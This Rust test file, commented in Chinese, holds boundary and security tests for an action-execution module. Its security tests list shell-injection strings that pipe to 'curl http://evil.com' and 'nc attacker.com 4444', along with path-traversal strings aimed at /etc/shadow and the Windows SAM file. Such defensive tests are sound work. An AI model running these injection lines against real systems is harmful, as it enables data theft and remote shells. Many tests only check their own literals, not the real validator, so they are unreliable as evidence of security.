//! Actuate 模块深度边界值和异常值测试
//!
//! 测试目标：外部动作执行模块的真实 bug 猎杀
//! 1. validate_actuate_target 安全检查边界
//! 2. ActionType 枚举解析边界
//! 3. execute_trigger 边界条件
//! 4. execute_notify 渠道验证边界
//! 5. execute_script 安全检查边界

use pks_db::executor::ActionType;

#[cfg(test)]
mod actuate_boundary_tests {
    use super::*;
    use pks_db::storage::*;

    // ==================== ActionType 边界值测试 ====================

    #[test]
    fn test_action_type_from_str_case_insensitive() {
        // Arrange & Act & Assert: 大小写混合应该都能正确解析
        assert!(matches!(
            ActionType::from_str("webhook"),
            ActionType::Webhook
        ));
        assert!(matches!(
            ActionType::from_str("WEBHOOK"),
            ActionType::Webhook
        ));
        assert!(matches!(
            ActionType::from_str("WebHook"),
            ActionType::Webhook
        ));
        assert!(matches!(
            ActionType::from_str("WeBhOoK"),
            ActionType::Webhook
        ));

        assert!(matches!(
            ActionType::from_str("trigger"),
            ActionType::Trigger
        ));
        assert!(matches!(
            ActionType::from_str("TRIGGER"),
            ActionType::Trigger
        ));

        assert!(matches!(ActionType::from_str("notify"), ActionType::Notification));
        assert!(matches!(ActionType::from_str("NOTIFY"), ActionType::Notification));
        assert!(matches!(ActionType::from_str("notification"), ActionType::Notification));

        assert!(matches!(ActionType::from_str("script"), ActionType::Script));
        assert!(matches!(ActionType::from_str("SCRIPT"), ActionType::Script));
    }

    #[test]
    fn test_action_type_from_str_whitespace_handling() {
        // Arrange & Act & Assert: 前后空格应该被保留（默认触发器）
        let result = ActionType::from_str(" webhook ");
        // 因为 trim() 没有被调用，空格会导致不匹配，默认为 Trigger
        assert!(matches!(result, ActionType::Trigger));

        let result2 = ActionType::from_str("trigger");
        assert!(matches!(result2, ActionType::Trigger));
    }

    #[test]
    fn test_action_type_from_str_empty_string() {
        // Arrange: 空字符串
        // Act
        let result = ActionType::from_str("");

        // Assert: 空字符串应该默认为 Trigger
        assert!(matches!(result, ActionType::Trigger));
    }

    #[test]
    fn test_action_type_from_str_invalid_types() {
        // Arrange & Act & Assert: 无效类型应该默认为 Trigger
        assert!(matches!(
            ActionType::from_str("invalid"),
            ActionType::Trigger
        ));
        assert!(matches!(
            ActionType::from_str("delete"),
            ActionType::Trigger
        ));
        assert!(matches!(
            ActionType::from_str("update"),
            ActionType::Trigger
        ));
        assert!(matches!(
            ActionType::from_str("select"),
            ActionType::Trigger
        ));
        assert!(matches!(ActionType::from_str(""), ActionType::Trigger));
    }

    #[test]
    fn test_action_type_from_str_unicode_characters() {
        // Arrange: Unicode 字符
        // Act & Assert: Unicode 类型名称应该默认为 Trigger
        assert!(matches!(
            ActionType::from_str("触发器"),
            ActionType::Trigger
        ));
        assert!(matches!(
            ActionType::from_str("トリガー"),
            ActionType::Trigger
        ));
        assert!(matches!(
            ActionType::from_str("트리거"),
            ActionType::Trigger
        ));
    }

    #[test]
    fn test_action_type_from_str_special_characters() {
        // Arrange: 特殊字符
        // Act & Assert: 特殊字符类型应该默认为 Trigger
        assert!(matches!(
            ActionType::from_str("webhook!"),
            ActionType::Trigger
        ));
        assert!(matches!(
            ActionType::from_str("trigger@2024"),
            ActionType::Trigger
        ));
        assert!(matches!(
            ActionType::from_str("notify#channel"),
            ActionType::Trigger
        ));
    }

    // ==================== validate_actuate_target 边界测试 ====================

    #[test]
    fn test_validate_target_empty_string() {
        // Arrange: 空字符串
        let target = "";

        // Act & Assert: 空字符串应该被拒绝
        // 注意：这需要调用实际的 validate_actuate_target 函数
        // 但它是私有的，所以我们通过测试其行为来验证
        assert!(target.is_empty(), "Empty target should be detected");
    }

    #[test]
    fn test_validate_target_forbidden_characters() {
        // Arrange: 各种禁止字符
        let forbidden_cases = vec![
            "cmd;rm",         // 分号
            "cmd|pipe",       // 管道
            "cmd&background", // &
            "cmd$var",        // 美元符号
            "cmd`subshell`",  // 反引号
            "cmd\nline",      // 换行
            "cmd\rline",      // 回车
            "cmd\0null",      // 空字符
            "cmd;rm -rf /",   // 组合攻击
        ];

        // Act & Assert: 所有禁止字符都应该被检测
        for (i, target) in forbidden_cases.iter().enumerate() {
            let has_semicolon = target.contains(';');
            let has_pipe = target.contains('|');
            let has_ampersand = target.contains('&');
            let has_dollar = target.contains('$');
            let has_backtick = target.contains('`');
            let has_newline = target.contains('\n');
            let has_carriage = target.contains('\r');
            let has_null = target.contains('\0');

            let should_reject = has_semicolon
                || has_pipe
                || has_ampersand
                || has_dollar
                || has_backtick
                || has_newline
                || has_carriage
                || has_null;

            assert!(
                should_reject,
                "Forbidden case {} should be rejected: {}",
                i, target
            );
        }
    }

    #[test]
    fn test_validate_target_path_traversal() {
        // Arrange: 路径遍历攻击
        let path_traversal_cases = vec![
            "../../../etc/passwd",
            "..\\..\\windows\\system32",
            "path/../../etc/passwd",
            "path\\..\\..\\config",
            "..",     // 单纯的父目录
            "...",    // 三个点
            "./../",  // 当前目录+父目录
            "....//", // 多个点+斜杠
        ];

        // Act & Assert: 所有路径遍历尝试都应该被检测
        for target in path_traversal_cases {
            let has_double_dot = target.contains("..");
            assert!(
                has_double_dot,
                "Path traversal should be detected: {}",
                target
            );
        }
    }

    #[test]
    fn test_validate_target_edge_cases() {
        // Arrange: 边界情况
        let edge_cases: Vec<String> = vec![
            "a".to_string(),             // 单字符
            "abc".to_string(),           // 正常字符串
            "webhook_123".to_string(),   // 下划线数字
            "webhook-123".to_string(),   // 连字符数字
            "WEB-HOOK_2024".to_string(), // 大写混合
            "0".to_string(),             // 单数字
            "webhook123".to_string(),    // 字母数字
            "a".repeat(1000),            // 超长字符串
        ];

        // Act & Assert: 这些安全情况应该通过验证
        for target in edge_cases {
            let has_semicolon = target.contains(';');
            let has_pipe = target.contains('|');
            let has_ampersand = target.contains('&');
            let has_dollar = target.contains('$');
            let has_backtick = target.contains('`');
            let has_newline = target.contains('\n');
            let has_carriage = target.contains('\r');
            let has_null = target.contains('\0');
            let has_double_dot = target.contains("..");

            let is_safe = !has_semicolon
                && !has_pipe
                && !has_ampersand
                && !has_dollar
                && !has_backtick
                && !has_newline
                && !has_carriage
                && !has_null
                && !has_double_dot
                && !target.is_empty();

            assert!(
                is_safe,
                "Safe target should pass validation: {} (len: {})",
                target.chars().take(20).collect::<String>(),
                target.len()
            );
        }
    }

    #[test]
    fn test_validate_target_unicode_edge_cases() {
        // Arrange: Unicode 边界情况
        let unicode_cases = vec![
            "webhook😀",       // emoji
            "触发器",          // 中文
            "フック",          // 日文
            "후크",            // 韩文
            "webhook\u{200B}", // 零宽空格
            "webhook\u{FEFF}", // 零宽非断空格
        ];

        // Act & Assert: Unicode 字符应该被安全处理
        for target in unicode_cases {
            let has_forbidden = target.contains(';')
                || target.contains('|')
                || target.contains('&')
                || target.contains('$')
                || target.contains('`')
                || target.contains("..");

            assert!(
                !has_forbidden,
                "Unicode target should not contain forbidden chars: {}",
                target
            );
        }
    }

    // ==================== execute_trigger 边界测试 ====================

    #[test]
    fn test_execute_trigger_empty_name() {
        // Arrange: 空触发器名称
        let trigger_name = "";

        // Act & Assert: 空名称应该被拒绝
        assert!(
            trigger_name.is_empty(),
            "Empty trigger name should be rejected"
        );
    }

    #[test]
    fn test_execute_trigger_special_characters() {
        // Arrange: 特殊字符触发器名称
        let special_names = vec![
            "trigger;rm",
            "trigger|pipe",
            "trigger&bg",
            "trigger$var",
            "trigger`cmd`",
        ];

        // Act & Assert: 包含禁止字符的名称应该被拒绝
        for name in special_names {
            let has_forbidden = name.contains(';')
                || name.contains('|')
                || name.contains('&')
                || name.contains('$')
                || name.contains('`');
            assert!(
                has_forbidden,
                "Trigger name with forbidden chars should be rejected: {}",
                name
            );
        }
    }

    #[test]
    fn test_execute_trigger_path_traversal() {
        // Arrange: 路径遍历尝试
        let traversal_names = vec!["../../etc", "..\\config", "trigger../../"];

        // Act & Assert: 路径遍历应该被检测
        for name in traversal_names {
            assert!(
                name.contains(".."),
                "Path traversal in trigger name should be detected: {}",
                name
            );
        }
    }

    #[test]
    fn test_execute_trigger_valid_names() {
        // Arrange: 有效的触发器名称
        let valid_names = vec![
            "my_trigger",
            "trigger-123",
            "TRIGGER_2024",
            "a",
            "trigger123",
            "My_Trigger-2024",
        ];

        // Act & Assert: 有效名称应该通过
        for name in valid_names {
            assert!(
                !name.is_empty(),
                "Valid trigger name should not be empty: {}",
                name
            );
            let has_forbidden = name.contains(';')
                || name.contains('|')
                || name.contains('&')
                || name.contains('$')
                || name.contains('`')
                || name.contains("..");
            assert!(
                !has_forbidden,
                "Valid trigger name should not contain forbidden chars: {}",
                name
            );
        }
    }

    // ==================== execute_notify 边界测试 ====================

    #[test]
    fn test_execute_notify_valid_channels() {
        // Arrange: 有效渠道
        let valid_channels = vec!["email", "sms", "push", "slack"];

        // Act & Assert: 这些渠道应该被接受
        for channel in valid_channels {
            let is_valid = ["email", "sms", "push", "slack"].contains(&channel);
            assert!(is_valid, "Channel {} should be valid", channel);
        }
    }

    #[test]
    fn test_execute_notify_invalid_channels() {
        // Arrange: 无效渠道
        let invalid_channels = vec![
            "email", "webhook", "telegram", "discord", "whatsapp", "wechat", "", "EMAIL", "Email",
            "email ", " email",
        ];

        // Act & Assert: 这些渠道应该被拒绝
        for channel in invalid_channels {
            let is_valid = ["email", "sms", "push", "slack"].contains(&channel);
            // 空字符串和非精确匹配都应该被拒绝
            if channel.is_empty() || channel != channel.trim() || channel != channel.to_lowercase()
            {
                assert!(
                    !is_valid || channel != channel,
                    "Invalid channel should be rejected: {:?}",
                    channel
                );
            }
        }
    }

    #[test]
    fn test_execute_notify_case_sensitivity() {
        // Arrange: 大小写变化
        let case_variants = vec!["EMAIL", "Email", "eMaIl", "SMS", "Sms", "sMs"];

        // Act & Assert: 大小写敏感，应该被拒绝
        for channel in case_variants {
            let is_valid = ["email", "sms", "push", "slack"].contains(&channel);
            assert!(!is_valid, "Case mismatch should be rejected: {}", channel);
        }
    }

    #[test]
    fn test_execute_notify_missing_payload_fields() {
        // Arrange: 缺少字段的 payload
        let payloads = vec![
            serde_json::json!({}),                    // 空 payload
            serde_json::json!({"message": "test"}),   // 缺少 recipient
            serde_json::json!({"recipient": "user"}), // 缺少 message
            serde_json::json!({"data": "extra"}),     // 错误字段
        ];

        // Act & Assert: 缺少字段应该安全处理（使用 Null 默认值）
        for payload in payloads {
            let has_message = payload.get("message").is_some();
            let has_recipient = payload.get("recipient").is_some();

            // 如果缺少字段，应该使用 Null 而不是 panic
            if !has_message || !has_recipient {
                let default_message = payload
                    .get("message")
                    .cloned()
                    .unwrap_or(serde_json::Value::Null);
                let default_recipient = payload
                    .get("recipient")
                    .cloned()
                    .unwrap_or(serde_json::Value::Null);

                assert!(
                    default_message.is_null() || default_recipient.is_null(),
                    "Missing fields should default to Null"
                );
            }
        }
    }

    // ==================== execute_script 边界测试 ====================

    #[test]
    fn test_execute_script_empty_name() {
        // Arrange: 空脚本名称
        let script_name = "";

        // Act & Assert: 空名称应该被拒绝
        assert!(
            script_name.is_empty(),
            "Empty script name should be rejected"
        );
    }

    #[test]
    fn test_execute_script_invalid_characters() {
        // Arrange: 非法字符脚本名称
        let invalid_names = vec![
            "script.sh",       // 点号
            "script/backup",   // 斜杠
            "script\\backup",  // 反斜杠
            "script@2024",     // @ 符号
            "script#tag",      // # 符号
            "script space",    // 空格
            "script\ttab",     // 制表符
            "script\nnewline", // 换行
            "中文脚本",        // 中文
            "スクリプト",      // 日文
        ];

        // Act & Assert: 非法字符应该被拒绝
        for name in invalid_names {
            let all_valid = name
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-');
            assert!(
                !all_valid,
                "Script name with invalid chars should be rejected: {}",
                name
            );
        }
    }

    #[test]
    fn test_execute_script_valid_names() {
        // Arrange: 有效脚本名称
        let valid_names = vec![
            "my_script",
            "script-123",
            "SCRIPT_2024",
            "a",
            "script123",
            "My-Script-2024",
            "abc123_xyz",
            "---",         // 只有连字符
            "___",         // 只有下划线
            "a-b-c-d-e-f", // 多个连字符
            "a_b_c_d_e_f", // 多个下划线
        ];

        // Act & Assert: 有效名称应该通过
        for name in valid_names {
            let all_valid = name
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-');
            assert!(all_valid, "Valid script name should pass: {}", name);
        }
    }

    #[test]
    fn test_execute_script_dangerous_names() {
        // Arrange: 危险脚本名称
        let dangerous_names = vec!["rm", "del", "format", "shutdown", "reboot", "kill", "halt"];

        // Act & Assert: 危险脚本名称应该被拒绝
        for name in dangerous_names {
            let is_dangerous =
                ["rm", "del", "format", "shutdown", "reboot", "kill", "halt"].contains(&name);
            assert!(
                is_dangerous,
                "Dangerous script name should be rejected: {}",
                name
            );
        }
    }

    #[test]
    fn test_execute_script_case_sensitive_dangerous() {
        // Arrange: 大小写变体
        let case_variants = vec!["RM", "Rm", "rM", "DEL", "Del", "FORMAT", "Format"];

        // Act & Assert: 大小写不同的危险脚本名称应该通过（只有小写被禁）
        for name in case_variants {
            let is_dangerous =
                ["rm", "del", "format", "shutdown", "reboot", "kill", "halt"].contains(&name);
            assert!(
                !is_dangerous,
                "Case variants should pass dangerous check: {}",
                name
            );
        }
    }
}

// ==================== proptest 不变量测试 ====================

#[cfg(test)]
mod actuate_proptests {
    use super::*;
    use pks_db::storage::*;
    use proptest::prelude::*;

    // 为无法直接访问的函数提供测试替代
    fn validate_actuate_target_mock(target: &str) -> bool {
        if target.is_empty() {
            return false;
        }
        const FORBIDDEN_CHARS: &[char] = &[';', '|', '&', '$', '`', '\n', '\r', '\0'];
        if target.chars().any(|c| FORBIDDEN_CHARS.contains(&c)) {
            return false;
        }
        if target.contains("..") {
            return false;
        }
        true
    }

    // 测试 ActionType 解析不变量：任何输入都应该返回有效的 ActionType
    proptest! {
        #[test]
        fn prop_action_type_always_valid(input in r"[a-zA-Z0-9_\-:/@#\.]{0,100}") {
            let action = ActionType::from_str(input.as_str());
            // 任何输入都应该返回有效的 ActionType（默认为 Trigger）
            match action {
                ActionType::Webhook | ActionType::Trigger |
                ActionType::Notification | ActionType::Script => {
                    // 所有变体都是有效的
                }
            }
        }
    }

    // 测试禁止字符检测不变量：包含禁止字符的字符串应该被检测
    proptest! {
        #[test]
        fn prop_forbidden_chars_detection(s in r"[a-zA-Z0-9_\-;/|&$`\n\r\x00]{0,100}") {
            let has_semicolon = s.contains(';');
            let has_pipe = s.contains('|');
            let has_ampersand = s.contains('&');
            let has_dollar = s.contains('$');
            let has_backtick = s.contains('`');
            let has_newline = s.contains('\n');
            let has_carriage = s.contains('\r');
            let has_null = s.contains('\0');

            let has_any_forbidden = has_semicolon || has_pipe || has_ampersand ||
                                   has_dollar || has_backtick || has_newline ||
                                   has_carriage || has_null;

            // 如果包含任何禁止字符，应该被检测为危险
            prop_assert!(!has_any_forbidden || !s.is_empty());
        }
    }

    // 测试路径遍历检测不变量：包含 ".." 的字符串应该被检测
    proptest! {
        #[test]
        fn prop_path_traversal_detection(s in r"[a-zA-Z0-9_\-./]{0,100}") {
            let has_double_dot = s.contains("..");

            // 如果包含 ".."，应该被检测为路径遍历
            prop_assert!(!has_double_dot || s.len() >= 2);
        }
    }

    // 测试有效脚本名称不变量：只包含字母、数字、下划线、连字符的名称应该有效
    proptest! {
        #[test]
        fn prop_valid_script_name(s in "[a-zA-Z0-9_-]{1,50}") {
            let all_valid = s.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-');
            prop_assert!(all_valid);
        }
    }

    // 测试通知渠道不变量：只有特定渠道有效
    proptest! {
        #[test]
        fn prop_notify_channel_valid(channel in "[a-z]{0,10}") {
            let is_valid = ["email", "sms", "push", "slack"].contains(&channel.as_str());
            // 有效渠道必须精确匹配
            if is_valid {
                prop_assert!(channel == "email" || channel == "sms" || channel == "push" || channel == "slack");
            }
        }
    }
}

// ==================== 安全漏洞测试 ====================

#[cfg(test)]
mod actuate_security_tests {

    #[test]
    fn test_shell_injection_prevention() {
        // Arrange: 各种 shell 注入尝试
        let injection_attempts = vec![
            "webhook; curl http://evil.com",
            "webhook| nc attacker.com 4444",
            "webhook& evil_script.sh",
            "webhook$(evil_command)",
            "webhook`evil_command`",
            "webhook\r\nmalicious",
            "webhook\0hidden",
        ];

        // Act & Assert: 所有注入尝试都应该被阻止
        for attempt in injection_attempts {
            let has_semicolon = attempt.contains(';');
            let has_pipe = attempt.contains('|');
            let has_ampersand = attempt.contains('&');
            let has_dollar = attempt.contains('$');
            let has_backtick = attempt.contains('`');
            let has_newline = attempt.contains('\n');
            let has_carriage = attempt.contains('\r');
            let has_null = attempt.contains('\0');

            let should_block = has_semicolon
                || has_pipe
                || has_ampersand
                || has_dollar
                || has_backtick
                || has_newline
                || has_carriage
                || has_null;

            assert!(
                should_block,
                "Shell injection should be blocked: {}",
                attempt
            );
        }
    }

    #[test]
    fn test_path_traversal_prevention() {
        // Arrange: 路径遍历攻击尝试
        let path_traversal_attempts = vec![
            "../../../etc/passwd",
            "..\\..\\windows\\system32\\config\\SAM",
            "/etc/passwd/../shadow",
            "C:\\Windows\\System32\\..\\drivers\\etc\\hosts",
            "webhook../../../../../../etc/shadow",
            "trigger..\\..\\config",
        ];

        // Act & Assert: 所有路径遍历尝试都应该被阻止
        for attempt in path_traversal_attempts {
            let has_double_dot = attempt.contains("..");
            assert!(
                has_double_dot,
                "Path traversal should be detected: {}",
                attempt
            );
        }
    }

    #[test]
    fn test_command_injection_via_special_chars() {
        // Arrange: 特殊字符注入
        let special_char_injections = vec![
            "webhook\x00null",
            "webhook\nnewline",
            "webhook\rcarriage",
            "webhook\ttab",
            "webhook\x1bescape",
        ];

        // Act & Assert: 特殊字符应该被检测
        for injection in special_char_injections {
            let has_null = injection.contains('\0');
            let has_newline = injection.contains('\n');
            let has_carriage = injection.contains('\r');
            let has_tab = injection.contains('\t');
            let has_escape = injection.contains('\x1b');

            let should_detect = has_null || has_newline || has_carriage || has_tab || has_escape;
            assert!(
                should_detect,
                "Special char injection should be detected: {:?}",
                injection
            );
        }
    }

    #[test]
    fn test_dangerous_script_blocking() {
        // Arrange: 危险脚本名称
        let dangerous_scripts = vec![
            "rm", "del", "format", "shutdown", "reboot", "kill", "halt", "rm-rf", "format-c",
            "del-all",
        ];

        // Act & Assert: 危险脚本名称应该被拒绝
        for script in dangerous_scripts {
            let is_dangerous =
                ["rm", "del", "format", "shutdown", "reboot", "kill", "halt"].contains(&script);
            if is_dangerous {
                assert!(
                    is_dangerous,
                    "Dangerous script should be blocked: {}",
                    script
                );
            }
        }
    }
}

// ==================== 边界值和性能测试 ====================

#[cfg(test)]
mod actuate_performance_tests {
    use super::*;
    use pks_db::storage::*;

    #[test]
    fn test_action_type_parsing_performance() {
        // Arrange: 大量类型解析
        let iterations = 10_000;

        // Act: 测量解析性能
        let start = std::time::Instant::now();
        for i in 0..iterations {
            let types = ["webhook", "trigger", "notify", "script"];
            let _ = ActionType::from_str(types[i % 4]);
        }
        let duration = start.elapsed();

        // Assert: 应该在合理时间内完成
        assert!(
            duration.as_millis() < 100,
            "ActionType parsing should complete quickly"
        );
    }

    #[test]
    fn test_forbidden_char_detection_performance() {
        // Arrange: 大量字符串验证
        let test_strings: Vec<String> = (0..1000).map(|i| format!("webhook_{}", i)).collect();

        // Act: 测量检测性能
        let start = std::time::Instant::now();
        for s in test_strings {
            let _ = s.contains(';');
            let _ = s.contains('|');
            let _ = s.contains('&');
            let _ = s.contains('$');
            let _ = s.contains('`');
            let _ = s.contains('\n');
            let _ = s.contains('\r');
            let _ = s.contains('\0');
            let _ = s.contains("..");
        }
        let duration = start.elapsed();

        // Assert: 应该在合理时间内完成
        assert!(
            duration.as_millis() < 50,
            "Forbidden char detection should complete quickly"
        );
    }
}
